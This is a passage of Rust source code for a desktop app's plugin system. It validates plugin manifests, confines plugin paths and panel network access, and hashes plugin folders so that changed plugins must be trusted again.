//! Plugins v0 (Milestone G, G-6 / G-7 / G-8): process-based extensions.
//!
//! A plugin is a directory holding `ante-plugin.json` in
//! `<project>/.ante/plugins/<id>/` or `<app data>/plugins/<id>/` (project wins
//! on an id clash). Nothing a plugin ships ever runs inside the app process:
//!
//! * **Commands** are executables inside the plugin dir. They get the input as
//!   JSON on stdin, answer with JSON on stdout (≤ 1 MB), run with cwd = the
//!   project, a scrubbed environment (no app tokens) and a timeout. stderr and
//!   exit codes go to `<app data>/plugins/logs/<id>.log` (rotated at 1 MB).
//! * **Panels** load in a child webview labelled `plugin-panel-*`, served by the
//!   `antepanel:` scheme from that plugin's dir only. No capability matches the
//!   label and [`guard_invoke`] rejects every app command except the two panel
//!   bridge commands, which only reach the panel's own plugin.
//! * **Schedules** fire from the Rust scheduler tick (`background_schedule`).
//!
//! Trust: project plugins are inert until the user trusts them for that
//! project. Trust records a hash of the manifest and every file in the plugin
//! folder, so any change asks again. User plugins are the user's own (created in app
//! data) and are trusted. Manifests are strict (`schemaVersion: 1`, unknown
//! fields rejected); an invalid plugin is listed with its error, never loaded.

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::io::{Read, Write};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{mpsc, Arc, Mutex};
use std::time::{Duration, Instant};
use tauri::ipc::Invoke;
use tauri::webview::{NewWindowResponse, WebviewBuilder};
use tauri::{
    AppHandle, Emitter, LogicalPosition, LogicalSize, Manager, Rect, Runtime, State, Webview,
    WebviewUrl, Window,
};

pub(crate) const MANIFEST: &str = "ante-plugin.json";
pub(crate) const SCHEMA_VERSION: u64 = 1;
/// Manifests with an `extension` block (packaged extensions). Version 1 stays
/// valid for every plugin that is not a package.
pub(crate) const SCHEMA_VERSION_EXTENSION: u64 = 2;
pub(crate) const MAX_OUTPUT: usize = 1024 * 1024;
const MAX_STDERR: usize = 64 * 1024;
const MAX_MANIFEST: u64 = 256 * 1024;
pub(crate) const LOG_ROTATE: u64 = 1024 * 1024;
const DEFAULT_TIMEOUT: u64 = 60;
const MAX_TIMEOUT: u64 = 600;
const MAX_PLUGINS_PER_ROOT: usize = 100;
const MAX_WATCHED: usize = 32;
const WATCH_INTERVAL: Duration = Duration::from_millis(1500);
/// Ids that would collide with files the app keeps in `<app data>/plugins/`.
const RESERVED_IDS: [&str; 1] = ["logs"];

pub(crate) const CHANGED_EVENT: &str = "ante-plugins-changed";
pub(crate) const PROMPT_EVENT: &str = "ante-plugin-schedule-prompt";
pub(crate) const PANEL_EVENT: &str = "plugin-panel-state";
pub(crate) const PANEL_SCHEME: &str = "antepanel";
pub(crate) const PANEL_PREFIX: &str = "plugin-panel-";
/// The only app commands a `plugin-panel-*` webview may invoke.
const PANEL_COMMANDS: [&str; 2] = ["plugin_panel_call", "plugin_panel_context"];
const PANEL_CSP_BEFORE: &str = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost http://127.0.0.1:* http://localhost:*";
const PANEL_CSP_AFTER: &str = "; frame-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'";
/// Most `panels[].connect` origins one panel may declare.
const MAX_PANEL_CONNECT: usize = 8;

/// The panel CSP: loopback plus the manifest-declared https origins (which the
/// trust dialog showed) in `connect-src`.
fn panel_csp(connect: &[String]) -> String {
    let extra: String = connect.iter().map(|o| format!(" {o}")).collect();
    format!("{PANEL_CSP_BEFORE}{extra}{PANEL_CSP_AFTER}")
}

/// Validates one `connect` entry and returns its normalized origin: https
/// only, a host, an optional port, no userinfo, path, query or fragment and no
/// wildcards.
fn normalize_connect_origin(raw: &str) -> Result<String, String> {
    let fail = |why: &str| Err(format!("\"{raw}\": {why}"));
    if raw.is_empty() || raw.len() > 253 || raw.chars().any(|c| c.is_whitespace() || c.is_control() || matches!(c, ';' | ',' | '\'' | '"' | '*')) {
        return fail("not a plain https origin like https://api.example.com");
    }
    let Ok(url) = url::Url::parse(raw) else { return fail("not a valid URL") };
    if url.scheme() != "https" {
        return fail("only https origins are allowed");
    }
    if url.host_str().is_none_or(|h| h.is_empty()) || !matches!(url.host(), Some(url::Host::Domain(_))) {
        return fail("needs a host name (IP addresses are not allowed)");
    }
    if !url.username().is_empty() || url.password().is_some() {
        return fail("must not contain credentials");
    }
    if url.query().is_some() || url.fragment().is_some() || !matches!(url.path(), "" | "/") {
        return fail("must be an origin only (no path, query or fragment)");
    }
    Ok(url.origin().ascii_serialization())
}

/// The service runtime (J-2a). Declared here rather than in `lib.rs` so the
/// plugin lane owns it; the file is `src/plugin_services.rs`.
#[path = "plugin_services.rs"]
pub mod plugin_services;

/// Optional, separately packaged extensions (schemaVersion 2 manifests,
/// `.anteext` packages, a local catalog, install / update / uninstall).
#[path = "plugin_extensions.rs"]
pub mod extensions;

pub(crate) const AUTHORING_SKILL_NAME: &str = "ante-plugin-authoring";
#[cfg(test)]
pub(crate) const AUTHORING_SKILL_MD: &str = "";

// ---------------------------------------------------------------------------
// Manifest

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Manifest {
    pub schema_version: u64,
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub commands: Vec<CommandSpec>,
    #[serde(default)]
    pub schedules: Vec<ScheduleSpec>,
    #[serde(default)]
    pub panels: Vec<PanelSpec>,
    #[serde(default)]
    pub mcp_servers: Option<serde_json::Map<String, Value>>,
    /// Items this plugin adds to the app's menu bar item (H-3).
    #[serde(default)]
    pub menu_bar: Vec<MenuBarSpec>,
    /// Supervised local servers (J-2a), shown through `service` panels.
    #[serde(default)]
    pub services: Vec<ServiceSpec>,
    /// schemaVersion 2 only: the packaged-extension block (version,
    /// publisher, compatibility, permissions, runtime, data). See
    /// `plugin_extensions.rs`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub extension: Option<extensions::ExtensionSpec>,
}

/// One `services[]` entry: a local server the host starts on a free loopback
/// port (see `plugin_services.rs`).
#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct ServiceSpec {
    pub id: String,
    /// Executable inside the plugin folder (same rules as `commands[].run`).
    pub run: String,
    /// Path probed for readiness (default `/`).
    #[serde(default)]
    pub ready_path: Option<String>,
    /// Seconds to wait for readiness (default 60, 5..180).
    #[serde(default)]
    pub start_timeout_sec: Option<u64>,
}

pub(crate) const MAX_SERVICES: usize = 4;
pub(crate) const DEFAULT_SERVICE_TIMEOUT: u64 = 60;
pub(crate) const SERVICE_TIMEOUT_RANGE: std::ops::RangeInclusive<u64> = 5..=180;
pub(crate) const MAX_URL_PATH: usize = 512;
/// `panels[].icon` values (the nav entry glyph); default `puzzle`.
pub(crate) const PANEL_ICONS: [&str; 14] = [
    "puzzle", "slides", "chart", "table", "code", "globe", "terminal", "file", "folder", "palette",
    "sparkles", "dashboard", "wrench", "book",
];
pub(crate) const DEFAULT_PANEL_ICON: &str = "puzzle";

/// A URL path for a service (`readyPath`, `panels[].path`, `plugins.openPanel
/// path`): starts with `/`, at most 512 characters, and cannot change the
/// origin (no scheme, host, `//` or backslashes).
pub(crate) fn check_url_path(path: &str) -> Result<(), String> {
    if !path.starts_with('/') {
        return Err(format!("\"{path}\" must start with /"));
    }
    if path.chars().count() > MAX_URL_PATH {
        return Err(format!("path is longer than {MAX_URL_PATH} characters"));
    }
    if path.starts_with("//")
        || path.contains('\\')
        || path.chars().any(|c| c.is_whitespace() || c.is_control())
    {
        return Err(format!("\"{path}\" must be a path like /deck (no scheme, host or spaces)"));
    }
    let base = url::Url::parse("http://127.0.0.1:1/").map_err(|e| e.to_string())?;
    match base.join(path) {
        Ok(joined) if joined.origin() == base.origin() => Ok(()),
        _ => Err(format!("\"{path}\" must be a path like /deck (no scheme or host)")),
    }
}

/// One `menuBar[]` entry: a titled menu row that runs a command, opens a
/// panel or starts a prompt session, optionally with a live value.
#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct MenuBarSpec {
    pub id: String,
    pub title: String,
    pub action: MenuBarAction,
    #[serde(default)]
    pub value: Option<MenuBarValue>,
}

/// Exactly one of the three.
#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct MenuBarAction {
    #[serde(default)]
    pub command: Option<String>,
    #[serde(default)]
    pub panel: Option<String>,
    #[serde(default)]
    pub prompt: Option<String>,
}

/// A command whose short text answer is shown beside the title (or as the
/// menu bar title), refreshed no faster than `intervalSec` (>= 15).
#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct MenuBarValue {
    pub command: String,
    pub interval_sec: u64,
}

const MAX_MENU_ITEMS: usize = 8;
const MAX_MENU_INTERVAL: u64 = 86_400;

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct CommandSpec {
    pub name: String,
    pub summary: String,
    #[serde(default = "object_schema")]
    pub input_schema: Value,
    pub run: String,
    #[serde(default)]
    pub mutates: bool,
    #[serde(default)]
    pub destructive: bool,
    #[serde(default)]
    pub timeout_sec: Option<u64>,
}

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct ScheduleSpec {
    pub cron: String,
    #[serde(default)]
    pub command: Option<String>,
    #[serde(default)]
    pub input: Option<Value>,
    #[serde(default)]
    pub prompt: Option<String>,
}

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct PanelSpec {
    pub id: String,
    pub title: String,
    /// A page inside the plugin folder (served by `antepanel:`). Exactly one
    /// of `entry` or `service`.
    #[serde(default)]
    pub entry: Option<String>,
    /// A `services[]` id: the panel shows that server in the preview pane.
    #[serde(default)]
    pub service: Option<String>,
    /// Path opened on the service (default `/`).
    #[serde(default)]
    pub path: Option<String>,
    /// Show in the sidebar / rail.
    #[serde(default)]
    pub nav: bool,
    /// One of [`PANEL_ICONS`] (default `puzzle`).
    #[serde(default)]
    pub icon: Option<String>,
    /// Extra https origins the panel may fetch from (added to `connect-src`;
    /// shown in the trust dialog). Loopback is always allowed.
    #[serde(default)]
    pub connect: Vec<String>,
}

fn object_schema() -> Value {
    json!({ "type": "object" })
}

pub(crate) fn valid_id(id: &str) -> bool {
    let mut chars = id.chars();
    matches!(chars.next(), Some(c) if c.is_ascii_lowercase() || c.is_ascii_digit())
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
        && id.len() <= 64
}

/// Resolves a manifest path (`bin/run`, `panel/index.html`) inside `dir`
/// (already canonical). Relative, no `..`, no backslashes, and the target —
/// symlinks followed — must exist inside `dir`.
pub(crate) fn resolve_inside(dir: &Path, rel: &str) -> Result<PathBuf, String> {
    if rel.trim().is_empty() {
        return Err("path is empty".into());
    }
    if rel.contains('\\') || rel.contains('\0') {
        return Err(format!("{rel}: use forward slashes"));
    }
    let given = Path::new(rel);
    if given.is_absolute() || rel.starts_with('/') {
        return Err(format!("{rel}: must be relative to the plugin folder"));
    }
    for part in given.components() {
        match part {
            Component::Normal(_) | Component::CurDir => {}
            _ => return Err(format!("{rel}: must not contain '..'")),
        }
    }
    let full = std::fs::canonicalize(dir.join(given)).map_err(|_| format!("{rel}: not found"))?;
    if !full.starts_with(dir) {
        return Err(format!("{rel}: resolves outside the plugin folder"));
    }
    if !full.is_file() {
        return Err(format!("{rel}: not a file"));
    }
    Ok(full)
}

#[cfg(unix)]
fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.permissions().mode() & 0o111 != 0)
}

#[cfg(not(unix))]
fn is_executable(_: &Path) -> bool {
    true
}

/// A manifest that passed every check, with its paths resolved.
#[derive(Debug, Clone)]
pub struct Loaded {
    pub manifest: Manifest,
    /// Aligned with `manifest.commands`.
    pub command_paths: Vec<PathBuf>,
    /// Aligned with `manifest.services`.
    pub service_paths: Vec<PathBuf>,
    pub crons: Vec<Cron>,
    pub hash: String,
    /// Like `hash` but without the root `ante-plugin.json` file: what must
    /// still match for the last good manifest to keep running after a broken
    /// edit (see `load_plugin`).
    pub rest_hash: String,
}

fn check_text(value: &str, field: &str, max: usize) -> Result<(), String> {
    if value.trim().is_empty() {
        return Err(format!("{field} is empty"));
    }
    if value.chars().count() > max {
        return Err(format!("{field} is longer than {max} characters"));
    }
    Ok(())
}

/// Parses and validates `raw` (the manifest bytes) for the plugin in `dir`.
pub(crate) fn parse_manifest(raw: &[u8], dir: &Path, folder: &str) -> Result<Loaded, String> {
    let value: Value =
        serde_json::from_slice(raw).map_err(|e| format!("{MANIFEST} is not valid JSON: {e}"))?;
    match value.get("schemaVersion").and_then(Value::as_u64) {
        Some(SCHEMA_VERSION | SCHEMA_VERSION_EXTENSION) => {}
        Some(other) => return Err(format!("Unsupported schemaVersion {other} (this app reads 1 and 2)")),
        None => return Err("schemaVersion is missing (use 1)".into()),
    }
    let manifest: Manifest =
        serde_json::from_value(value).map_err(|e| format!("{MANIFEST}: {e}"))?;
    if serde_json::to_string(&manifest).is_ok_and(|text| text.to_ascii_lowercase().contains(".ds_store")) {
        return Err(format!("{FINDERS} belongs to Finder, which changes it: use another name"));
    }
    if !valid_id(&manifest.id) {
        return Err(format!("id \"{}\" must match ^[a-z0-9][a-z0-9-]*$", manifest.id));
    }
    if manifest.id != folder {
        return Err(format!(
            "id \"{}\" must equal its folder name \"{folder}\"",
            manifest.id
        ));
    }
    check_text(&manifest.name, "name", 80)?;
    if manifest.description.chars().count() > 1000 {
        return Err("description is longer than 1000 characters".into());
    }
    let mut names = BTreeSet::new();
    let mut command_paths = Vec::new();
    for command in &manifest.commands {
        if !valid_id(&command.name) {
            return Err(format!(
                "command \"{}\": name must match ^[a-z0-9][a-z0-9-]*$",
                command.name
            ));
        }
        if !names.insert(command.name.clone()) {
            return Err(format!("command \"{}\" is listed twice", command.name));
        }
        check_text(&command.summary, &format!("command \"{}\" summary", command.name), 500)?;
        if !command.input_schema.is_object()
            || command.input_schema.get("type").and_then(Value::as_str) != Some("object")
        {
            return Err(format!(
                "command \"{}\": inputSchema must be a JSON Schema with \"type\": \"object\"",
                command.name
            ));
        }
        if let Some(t) = command.timeout_sec {
            if t == 0 || t > MAX_TIMEOUT {
                return Err(format!(
                    "command \"{}\": timeoutSec must be 1..{MAX_TIMEOUT}",
                    command.name
                ));
            }
        }
        let path = resolve_inside(dir, &command.run)
            .map_err(|e| format!("command \"{}\" run: {e}", command.name))?;
        if !is_executable(&path) {
            return Err(format!(
                "command \"{}\" run: {} is not executable (chmod +x)",
                command.name, command.run
            ));
        }
        command_paths.push(path);
    }
    let mut crons = Vec::new();
    for (index, schedule) in manifest.schedules.iter().enumerate() {
        let label = format!("schedules[{index}]");
        crons.push(Cron::parse(&schedule.cron).map_err(|e| format!("{label} cron: {e}"))?);
        match (&schedule.command, &schedule.prompt) {
            (Some(command), None) => {
                if !names.contains(command) {
                    return Err(format!("{label}: no command named \"{command}\""));
                }
            }
            (None, Some(prompt)) => {
                check_text(prompt, &format!("{label} prompt"), 8000)?;
                if schedule.input.is_some() {
                    return Err(format!("{label}: input is only for command schedules"));
                }
            }
            _ => return Err(format!("{label}: set exactly one of command or prompt")),
        }
    }
    if manifest.services.len() > MAX_SERVICES {
        return Err(format!("services lists more than {MAX_SERVICES} entries"));
    }
    let mut service_ids = BTreeSet::new();
    let mut service_paths = Vec::new();
    for service in &manifest.services {
        let label = format!("service \"{}\"", service.id);
        if !valid_id(&service.id) {
            return Err(format!("{label}: id must match ^[a-z0-9][a-z0-9-]*$"));
        }
        if !service_ids.insert(service.id.clone()) {
            return Err(format!("{label} is listed twice"));
        }
        if let Some(path) = &service.ready_path {
            check_url_path(path).map_err(|e| format!("{label} readyPath: {e}"))?;
        }
        if let Some(t) = service.start_timeout_sec {
            if !SERVICE_TIMEOUT_RANGE.contains(&t) {
                return Err(format!(
                    "{label}: startTimeoutSec must be {}..{}",
                    SERVICE_TIMEOUT_RANGE.start(),
                    SERVICE_TIMEOUT_RANGE.end()
                ));
            }
        }
        let path = resolve_inside(dir, &service.run).map_err(|e| format!("{label} run: {e}"))?;
        if !is_executable(&path) {
            return Err(format!("{label} run: {} is not executable (chmod +x)", service.run));
        }
        service_paths.push(path);
    }
    let mut panel_ids = BTreeSet::new();
    for panel in &manifest.panels {
        if !valid_id(&panel.id) {
            return Err(format!("panel \"{}\": id must match ^[a-z0-9][a-z0-9-]*$", panel.id));
        }
        if !panel_ids.insert(panel.id.clone()) {
            return Err(format!("panel \"{}\" is listed twice", panel.id));
        }
        check_text(&panel.title, &format!("panel \"{}\" title", panel.id), 80)?;
        match (&panel.entry, &panel.service) {
            (Some(entry), None) => {
                resolve_inside(dir, entry)
                    .map_err(|e| format!("panel \"{}\" entry: {e}", panel.id))?;
            }
            (None, Some(service)) => {
                if !service_ids.contains(service) {
                    return Err(format!("panel \"{}\": no service named \"{service}\"", panel.id));
                }
                if !panel.connect.is_empty() {
                    return Err(format!(
                        "panel \"{}\": connect is only for entry panels (a service panel loads its own server)",
                        panel.id
                    ));
                }
            }
            _ => {
                return Err(format!("panel \"{}\": set exactly one of entry or service", panel.id))
            }
        }
        if let Some(path) = &panel.path {
            check_url_path(path).map_err(|e| format!("panel \"{}\" path: {e}", panel.id))?;
        }
        if let Some(icon) = &panel.icon {
            if !PANEL_ICONS.contains(&icon.as_str()) {
                return Err(format!(
                    "panel \"{}\" icon \"{icon}\": use one of {}",
                    panel.id,
                    PANEL_ICONS.join(", ")
                ));
            }
        }
        if panel.connect.len() > MAX_PANEL_CONNECT {
            return Err(format!(
                "panel \"{}\": connect lists more than {MAX_PANEL_CONNECT} origins",
                panel.id
            ));
        }
        for origin in &panel.connect {
            let normal = normalize_connect_origin(origin)
                .map_err(|e| format!("panel \"{}\" connect {e}", panel.id))?;
            if normal != *origin {
                return Err(format!(
                    "panel \"{}\" connect \"{origin}\": write it as \"{normal}\"",
                    panel.id
                ));
            }
        }
    }
    let mut item_ids = BTreeSet::new();
    if manifest.menu_bar.len() > MAX_MENU_ITEMS {
        return Err(format!("menuBar lists more than {MAX_MENU_ITEMS} items"));
    }
    for item in &manifest.menu_bar {
        let label = format!("menuBar \"{}\"", item.id);
        if !valid_id(&item.id) {
            return Err(format!("{label}: id must match ^[a-z0-9][a-z0-9-]*$"));
        }
        if !item_ids.insert(item.id.clone()) {
            return Err(format!("{label} is listed twice"));
        }
        check_text(&item.title, &format!("{label} title"), 40)?;
        let action = &item.action;
        match (&action.command, &action.panel, &action.prompt) {
            (Some(command), None, None) => {
                if !names.contains(command) {
                    return Err(format!("{label} action: no command named \"{command}\""));
                }
            }
            (None, Some(panel), None) => {
                if !panel_ids.contains(panel) {
                    return Err(format!("{label} action: no panel named \"{panel}\""));
                }
            }
            (None, None, Some(prompt)) => {
                check_text(prompt, &format!("{label} action prompt"), 8000)?;
            }
            _ => {
                return Err(format!(
                    "{label} action: set exactly one of command, panel or prompt"
                ))
            }
        }
        if let Some(value) = &item.value {
            if !names.contains(&value.command) {
                return Err(format!("{label} value: no command named \"{}\"", value.command));
            }
            if value.interval_sec < crate::menubar::MIN_INTERVAL_SEC
                || value.interval_sec > MAX_MENU_INTERVAL
            {
                return Err(format!(
                    "{label} value: intervalSec must be {}..{MAX_MENU_INTERVAL}",
                    crate::menubar::MIN_INTERVAL_SEC
                ));
            }
        }
    }
    extensions::validate_manifest(&manifest, &extensions::Host::current())?;
    let (hash, rest_hash) = trust_hash_pair(raw, dir, TRUST_MAX_FILES, TRUST_MAX_BYTES)?;
    Ok(Loaded { manifest, command_paths, service_paths, crons, hash, rest_hash })
}

/// Bounds on what trust hashes: a plugin folder past these is invalid.
const TRUST_MAX_FILES: usize = 2000;
const TRUST_MAX_DIRS: usize = 1000;
const TRUST_MAX_BYTES: u64 = 50 * 1024 * 1024;

/// What tells a file from its earlier self without reading it. The time of modification can be set back, the time of the
/// last change of its entry (`ctime`) cannot.
type FileStamp = (Option<std::time::SystemTime>, u64, [i64; 4]);

fn file_stamp(meta: &std::fs::Metadata) -> FileStamp {
    #[cfg(unix)]
    let entry = {
        use std::os::unix::fs::MetadataExt;
        [meta.dev() as i64, meta.ino() as i64, meta.ctime(), meta.ctime_nsec()]
    };
    #[cfg(not(unix))]
    let entry = [0; 4];
    (meta.modified().ok(), meta.len(), entry)
}

/// Per-file content digests keyed by path, reused while the stamp holds, so
/// the 1.5 s watcher / 15 s scheduler re-discovery only stats files.
type DigestCache = HashMap<PathBuf, (FileStamp, [u8; 32])>;
static DIGESTS: std::sync::LazyLock<Mutex<DigestCache>> =
    std::sync::LazyLock::new(|| Mutex::new(HashMap::new()));

fn file_digest(path: &Path, meta: &std::fs::Metadata) -> Result<[u8; 32], String> {
    let stamp = file_stamp(meta);
    if let Some((known, digest)) = DIGESTS.lock().unwrap().get(path) {
        if *known == stamp && stamp.0.is_some() {
            return Ok(*digest);
        }
    }
    let bytes = std::fs::read(path).map_err(|e| format!("Cannot read {}: {e}", path.display()))?;
    let digest: [u8; 32] = Sha256::digest(&bytes).into();
    let mut cache = DIGESTS.lock().unwrap();
    if cache.len() > 20_000 {
        cache.clear();
    }
    cache.insert(path.to_path_buf(), (stamp, digest));
    Ok(digest)
}

/// What trust covers: the manifest bytes plus the whole plugin folder — every
/// regular file (sorted relative path, executable bit, contents) and every
/// symlink's target text — so interpreted scripts, `skills/`,
/// `instructions.md` and panel files all ask for trust again when they change.
/// `.DS_Store` files are skipped. Past 2000 files, 1000 dirs or 50 MB the
/// plugin is invalid.
#[cfg(test)]
pub(crate) fn trust_hash(manifest: &[u8], dir: &Path) -> Result<String, String> {
    trust_hash_bounded(manifest, dir, TRUST_MAX_FILES, TRUST_MAX_BYTES)
}

#[cfg(test)]
fn trust_hash_bounded(
    manifest: &[u8],
    dir: &Path,
    max_files: usize,
    max_bytes: u64,
) -> Result<String, String> {
    trust_hash_pair(manifest, dir, max_files, max_bytes).map(|(hash, _)| hash)
}

/// `(trust hash, hash of everything except the root manifest file)`.
fn trust_hash_pair(
    manifest: &[u8],
    dir: &Path,
    max_files: usize,
    max_bytes: u64,
) -> Result<(String, String), String> {
    enum Kind {
        File { exec: bool },
        Link(PathBuf),
    }
    let mut entries: Vec<(String, PathBuf, std::fs::Metadata, Kind)> = Vec::new();
    let mut stack = vec![(dir.to_path_buf(), String::new())];
    let mut dirs = 0usize;
    let mut total = 0u64;
    while let Some((current, prefix)) = stack.pop() {
        dirs += 1;
        if dirs > TRUST_MAX_DIRS {
            return Err(format!("Plugin folder has more than {TRUST_MAX_DIRS} folders"));
        }
        let read = std::fs::read_dir(&current)
            .map_err(|e| format!("Cannot read {}: {e}", current.display()))?;
        for entry in read.flatten() {
            let Some(name) = entry.file_name().to_str().map(str::to_string) else {
                return Err(format!("{}: file names must be UTF-8", current.display()));
            };
            let rel = format!("{prefix}{name}");
            let path = entry.path();
            let Ok(meta) = std::fs::symlink_metadata(&path) else { continue };
            if finders(&name, &path, &meta) {
                continue;
            }
            let kind = if meta.file_type().is_symlink() {
                Kind::Link(std::fs::read_link(&path).unwrap_or_default())
            } else if meta.is_dir() {
                stack.push((path, format!("{rel}/")));
                continue;
            } else if meta.is_file() {
                total += meta.len();
                Kind::File { exec: is_executable(&path) }
            } else {
                continue;
            };
            entries.push((rel, path, meta, kind));
            if entries.len() > max_files {
                return Err(format!("Plugin folder has more than {max_files} files"));
            }
            if total > max_bytes {
                return Err(format!(
                    "Plugin folder is larger than {} MB",
                    max_bytes / (1024 * 1024)
                ));
            }
        }
    }
    entries.sort_by(|a, b| a.0.cmp(&b.0));
    let mut hasher = Sha256::new();
    let mut rest = Sha256::new();
    hasher.update(b"ante-plugin-v2\0");
    hasher.update((manifest.len() as u64).to_le_bytes());
    hasher.update(manifest);
    rest.update(b"ante-plugin-rest-v1\0");
    for (rel, path, meta, kind) in &entries {
        let in_rest = rel != MANIFEST;
        let mut feed = |bytes: &[u8]| {
            hasher.update(bytes);
            if in_rest {
                rest.update(bytes);
            }
        };
        feed(&(rel.len() as u64).to_le_bytes());
        feed(rel.as_bytes());
        match kind {
            Kind::File { exec } => {
                feed(if *exec { b"x" } else { b"f" });
                feed(&file_digest(path, meta)?);
            }
            Kind::Link(target) => {
                let target = target.to_string_lossy();
                feed(b"l");
                feed(&(target.len() as u64).to_le_bytes());
                feed(target.as_bytes());
            }
        }
    }
    let hex = |digest: &[u8]| digest.iter().map(|b| format!("{b:02x}")).collect::<String>();
    Ok((hex(&hasher.finalize()), hex(&rest.finalize())))
}

/// Hash of the plugin folder without its root manifest file.
fn rest_hash(dir: &Path) -> Result<String, String> {
    trust_hash_pair(b"", dir, TRUST_MAX_FILES, TRUST_MAX_BYTES).map(|(_, rest)| rest)
}

/// The file that Finder keeps in a folder it has shown, and changes on its own. It is left out of the hashes, so nothing in a
/// manifest may use that name (`parse_manifest`), and a folder, a link or a program of that name counts like any other.
fn finders(name: &str, path: &Path, meta: &std::fs::Metadata) -> bool {
    name == FINDERS && meta.is_file() && !is_executable(path)
}

const FINDERS: &str = ".DS_Store";

/// Content hash used to compare an installed bundled plugin with the copy in
/// the app's Resources: relative paths and file contents (and, for the
/// installed side, symlink targets). The root `.ante-bundled` marker and
/// `.DS_Store` are skipped, and executable bits are ignored (the installer
/// restores them on the files the manifest runs, and a bit alone does not
/// change what the plugin does). `skip_links` is set for the Resources side,
/// because the installer never copies symlinks; an installed folder that has
/// one therefore never matches.
fn tree_content_hash(dir: &Path, skip_links: bool) -> Result<String, String> {
    let mut entries: Vec<(String, Option<[u8; 32]>, String)> = Vec::new();
    let mut stack = vec![(dir.to_path_buf(), String::new())];
    let mut dirs = 0usize;
    let mut total = 0u64;
    while let Some((current, prefix)) = stack.pop() {
        dirs += 1;
        if dirs > TRUST_MAX_DIRS {
            return Err("too many folders".into());
        }
        let read = std::fs::read_dir(&current).map_err(|e| format!("{}: {e}", current.display()))?;
        for entry in read.flatten() {
            let Some(name) = entry.file_name().to_str().map(str::to_string) else {
                return Err("file names must be UTF-8".into());
            };
            if prefix.is_empty() && name == BUNDLED_MARKER {
                continue;
            }
            let rel = format!("{prefix}{name}");
            let path = entry.path();
            let Ok(meta) = std::fs::symlink_metadata(&path) else { continue };
            if finders(&name, &path, &meta) {
                continue;
            }
            if meta.file_type().is_symlink() {
                if !skip_links {
                    let target = std::fs::read_link(&path).unwrap_or_default();
                    entries.push((rel, None, target.to_string_lossy().into_owned()));
                }
            } else if meta.is_dir() {
                stack.push((path, format!("{rel}/")));
                continue;
            } else if meta.is_file() {
                total += meta.len();
                entries.push((rel, Some(file_digest(&path, &meta)?), String::new()));
            } else {
                continue;
            }
            if entries.len() > TRUST_MAX_FILES || total > TRUST_MAX_BYTES {
                return Err("plugin folder is too large".into());
            }
        }
    }
    entries.sort_by(|a, b| a.0.cmp(&b.0));
    let mut hasher = Sha256::new();
    hasher.update(b"ante-bundled-content-v1\0");
    for (rel, digest, link) in &entries {
        hasher.update((rel.len() as u64).to_le_bytes());
        hasher.update(rel.as_bytes());
        match digest {
            Some(digest) => {
                hasher.update(b"f");
                hasher.update(digest);
            }
            None => {
                hasher.update(b"l");
                hasher.update((link.len() as u64).to_le_bytes());
                hasher.update(link.as_bytes());
            }
        }
    }
    Ok(hasher.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

/// Bundled plugin id → content hash of its copy in the app's Resources,
/// registered at launch by [`register_bundled_references`]. A plugin the app
/// installed is "built in" (trusted without asking) only while its folder
/// still hashes to this; with no entry nothing is built in.
static BUNDLED_REFERENCE: std::sync::LazyLock<Mutex<HashMap<String, String>>> =
    std::sync::LazyLock::new(|| Mutex::new(HashMap::new()));

/// The Resources hash of every bundled plugin under `src_root`.
fn bundled_reference_table(src_root: &Path) -> HashMap<String, String> {
    let mut table = HashMap::new();
    let Ok(entries) = std::fs::read_dir(src_root) else { return table };
    for entry in entries.flatten() {
        let dir = entry.path();
        if !dir.is_dir() || !dir.join(MANIFEST).is_file() {
            continue;
        }
        let Some(id) = dir.file_name().and_then(|n| n.to_str()).map(str::to_string) else {
            continue;
        };
        if let Ok(hash) = tree_content_hash(&dir, true) {
            table.insert(id, hash);
        }
    }
    table
}

/// Records the Resources hash of every bundled plugin under `src_root`.
/// Replaces the whole table, so a plugin that left the bundle stops being
/// built in.
pub(crate) fn register_bundled_references(src_root: &Path) {
    *BUNDLED_REFERENCE.lock().unwrap() = bundled_reference_table(src_root);
}

/// Whether `dir` is the app's own bundled plugin `id`, unmodified: it carries
/// the installer's marker (a regular file, not a symlink) and its content
/// hash equals the one recorded from the app's Resources.
fn is_builtin(id: &str, dir: &Path) -> bool {
    let Some(reference) = BUNDLED_REFERENCE.lock().unwrap().get(id).cloned() else { return false };
    let marker = std::fs::symlink_metadata(dir.join(BUNDLED_MARKER)).is_ok_and(|m| m.is_file());
    marker && tree_content_hash(dir, false).is_ok_and(|hash| hash == reference)
}

// ---------------------------------------------------------------------------
// Discovery

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Scope {
    Project,
    User,
}

#[derive(Debug, Clone)]
pub struct Plugin {
    pub id: String,
    pub scope: Scope,
